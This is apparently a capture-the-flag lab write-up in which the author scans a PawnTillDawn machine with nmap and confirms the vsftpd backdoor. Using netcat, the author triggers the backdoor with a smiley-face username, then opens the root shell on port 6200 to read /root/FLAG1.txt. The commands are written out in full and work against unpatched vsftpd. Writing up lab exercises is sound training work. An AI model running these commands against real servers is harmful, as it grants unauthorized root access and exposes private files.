# PawntillDawn_12
Pawntilldawn IP 10.150.150.12

First we ping 10.150.150.12

<img width="493" height="145" alt="image" src="https://github.com/user-attachments/assets/47e0c5ec-8a9d-4395-9fad-293dad6e6414" />

as we can see we successfully ping 10.150.150.12

________

now we run nmap to scan which port open and services

nmap -Pn -F --unprivileged -sV 10.150.150.12

<img width="625" height="398" alt="image" src="https://github.com/user-attachments/assets/88bc199b-aafa-4345-ad77-d6c8fbee043e" />

we did find port 21 and port 22 open 

______


now we scan for vulnerability scan 

nmap -Pn --unprivileged -p21 --script ftp-vsftpd-backdoor 10.150.150.12

<img width="626" height="386" alt="image" src="https://github.com/user-attachments/assets/765d84d6-9583-4364-9e13-163d9a8f32c8" />

it confirm that vsftpd are exploitable

____

now we will trigger the backdoor 

(echo "USER hello:)"; echo "PASS password"; sleep 1) | nc -nv 10.150.150.12 21

<img width="625" height="121" alt="image" src="https://github.com/user-attachments/assets/f9bb626e-7fbc-46b4-b8d5-bafbc4986546" />

___

now we need to connect to backdoor 

(echo "id; cat /root/FLAG1.txt"; sleep 1) | nc -nv 10.150.150.12 6200

<img width="618" height="104" alt="image" src="https://github.com/user-attachments/assets/b61151ad-0ed2-492e-baad-4595f6468a44" />

we can see the flag has been captured 

(5ee499eb5d0b8e4269b13483e57adaa0b3815f48)




